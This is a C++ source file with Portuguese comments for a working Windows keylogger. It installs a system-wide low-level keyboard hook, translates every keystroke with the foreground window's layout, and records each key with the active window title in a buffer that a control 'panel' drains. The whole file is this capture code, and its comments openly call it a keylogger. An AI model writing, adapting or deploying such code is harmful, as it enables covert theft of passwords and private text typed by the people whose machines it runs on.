// language: C++, file: keylog_live.cpp
// WH_KEYBOARD_LL em thread propria, com bomba de mensagens. Traduz a tecla
// usando o layout da janela que estava em foco, entao acento e cedilha saem
// certos. Buffer circular em memoria, drenado pelo painel.

#include "keylog_live.h"

#include <windows.h>

#include <atomic>
#include <cstring>
#include <deque>
#include <mutex>
#include <thread>

namespace {

std::mutex g_lock;
std::deque<KeyEvent> g_events;
std::thread g_thread;
HHOOK g_hook = nullptr;
// 0 = parado, 1 = subindo, 2 = rodando, 3 = falhou
std::atomic<int> g_state{0};
std::atomic<long> g_last_error{0};

constexpr size_t kMaxEvents = 1200;

std::string narrow(const wchar_t* text) {
    if (!text || !*text) return {};
    const int size = WideCharToMultiByte(CP_UTF8, 0, text, -1, nullptr, 0, nullptr, nullptr);
    if (size <= 1) return {};
    std::string out(static_cast<size_t>(size - 1), '\0');
    WideCharToMultiByte(CP_UTF8, 0, text, -1, out.data(), size, nullptr, nullptr);
    return out;
}

std::string active_window() {
    wchar_t title[512] = {};
    GetWindowTextW(GetForegroundWindow(), title, static_cast<int>(std::size(title)));
    return narrow(title);
}

const char* special_name(unsigned int vk) {
    switch (vk) {
        case VK_RETURN: return "Enter";
        case VK_BACK: return "Backspace";
        case VK_TAB: return "Tab";
        case VK_ESCAPE: return "Esc";
        case VK_DELETE: return "Delete";
        case VK_INSERT: return "Insert";
        case VK_HOME: return "Home";
        case VK_END: return "End";
        case VK_PRIOR: return "PageUp";
        case VK_NEXT: return "PageDown";
        case VK_LEFT: return "Left";
        case VK_RIGHT: return "Right";
        case VK_UP: return "Up";
        case VK_DOWN: return "Down";
        case VK_SPACE: return "Space";
        case VK_LSHIFT: case VK_RSHIFT: return "Shift";
        case VK_LCONTROL: case VK_RCONTROL: return "Ctrl";
        case VK_LMENU: case VK_RMENU: return "Alt";
        case VK_LWIN: case VK_RWIN: return "Win";
        case VK_CAPITAL: return "CapsLock";
        case VK_SNAPSHOT: return "PrintScreen";
        case VK_OEM_1: return ";";
        case VK_OEM_PLUS: return "=";
        case VK_OEM_COMMA: return ",";
        case VK_OEM_MINUS: return "-";
        case VK_OEM_PERIOD: return ".";
        case VK_OEM_2: return "/";
        case VK_OEM_3: return "`";
        case VK_OEM_4: return "[";
        case VK_OEM_5: return "\\";
        case VK_OEM_6: return "]";
        case VK_OEM_7: return "'";
        default: return nullptr;
    }
}

// Traduz a tecla com o layout da janela em foco: e o que faz acento funcionar.
std::string translate(unsigned int vk, unsigned int scan) {
    if (const char* name = special_name(vk)) return name;

    BYTE keyboard[256] = {};
    if (!GetKeyboardState(keyboard)) {
        memset(keyboard, 0, sizeof(keyboard));
    }
    // A LL hook roda antes do estado global refletir a tecla: monta o estado
    // na mao para shift/caps/acento saírem certos.
    if (GetAsyncKeyState(VK_SHIFT) & 0x8000) {
        keyboard[VK_SHIFT] = 0x80;
        keyboard[VK_LSHIFT] = 0x80;
    }
    if (GetAsyncKeyState(VK_CAPITAL) & 0x0001) keyboard[VK_CAPITAL] = 0x01;
    if (GetAsyncKeyState(VK_CONTROL) & 0x8000) keyboard[VK_CONTROL] = 0x80;
    if (GetAsyncKeyState(VK_MENU) & 0x8000) keyboard[VK_MENU] = 0x80;
    keyboard[vk] = 0x80;

    HWND foreground = GetForegroundWindow();
    const DWORD thread = foreground ? GetWindowThreadProcessId(foreground, nullptr) : 0;
    const HKL layout = GetKeyboardLayout(thread ? thread : GetCurrentThreadId());

    wchar_t buffer[8] = {};
    const int count = ToUnicodeEx(vk, scan, keyboard, buffer, 8, 0, layout);
    if (count <= 0) {
        if (vk >= VK_F1 && vk <= VK_F24) {
            return "F" + std::to_string(vk - VK_F1 + 1);
        }
        return {};
    }
    buffer[count < 8 ? count : 7] = L'\0';
    std::string text = narrow(buffer);
    // tecla de controle gera caractere invisivel: descarta
    for (char ch : text) {
        if (static_cast<unsigned char>(ch) >= 0x20) return text;
    }
    return {};
}

LRESULT CALLBACK hook_proc(int code, WPARAM wparam, LPARAM lparam) {
    if (code == HC_ACTION && (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN)) {
        const auto* info = reinterpret_cast<KBDLLHOOKSTRUCT*>(lparam);
        // ignora tecla injetada: keylogger por software nao deve se ouvir
        if (!(info->flags & LLKHF_INJECTED)) {
            std::string text = translate(info->vkCode, info->scanCode);
            if (!text.empty()) {
                KeyEvent event;
                event.tick = GetTickCount64();
                event.vk = info->vkCode;
                event.text = std::move(text);
                event.window = active_window();
                std::lock_guard<std::mutex> guard(g_lock);
                g_events.push_back(std::move(event));
                while (g_events.size() > kMaxEvents) g_events.pop_front();
            }
        }
    }
    return CallNextHookEx(nullptr, code, wparam, lparam);
}

void thread_body() {
    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, hook_proc, GetModuleHandleW(nullptr), 0);
    if (!g_hook) {
        g_last_error.store(static_cast<long>(GetLastError()));
        g_state.store(3);
        return;
    }
    g_state.store(2);

    MSG message;
    while (g_state.load() == 2) {
        while (PeekMessageW(&message, nullptr, 0, 0, PM_REMOVE)) {
            TranslateMessage(&message);
            DispatchMessageW(&message);
        }
        Sleep(8);
    }
    if (g_hook) {
        UnhookWindowsHookEx(g_hook);
        g_hook = nullptr;
    }
}

}  // namespace

bool keylog_live_start() {
    if (g_state.load() == 2) return true;
    if (g_state.load() == 1) {
        for (int i = 0; i < 60 && g_state.load() == 1; ++i) Sleep(50);
        return g_state.load() == 2;
    }

    {
        std::lock_guard<std::mutex> guard(g_lock);
        g_events.clear();
    }
    g_last_error.store(0);
    g_state.store(1);
    if (g_thread.joinable()) g_thread.join();
    g_thread = std::thread(thread_body);

    // espera de verdade a thread instalar o hook: Sleep(60) fixo era corrida
    for (int i = 0; i < 60 && g_state.load() == 1; ++i) Sleep(50);

    if (g_state.load() != 2) {
        g_state.store(0);
        if (g_thread.joinable()) g_thread.join();
        return false;
    }
    return true;
}

void keylog_live_stop() {
    if (g_state.load() == 0) return;
    g_state.store(0);
    if (g_thread.joinable()) g_thread.join();
    g_hook = nullptr;
}

bool keylog_live_running() { return g_state.load() == 2; }

long keylog_live_last_error() { return g_last_error.load(); }

std::vector<KeyEvent> keylog_live_take() {
    std::lock_guard<std::mutex> guard(g_lock);
    std::vector<KeyEvent> out;
    out.reserve(g_events.size());
    while (!g_events.empty()) {
        out.push_back(std::move(g_events.front()));
        g_events.pop_front();
    }
    return out;
}
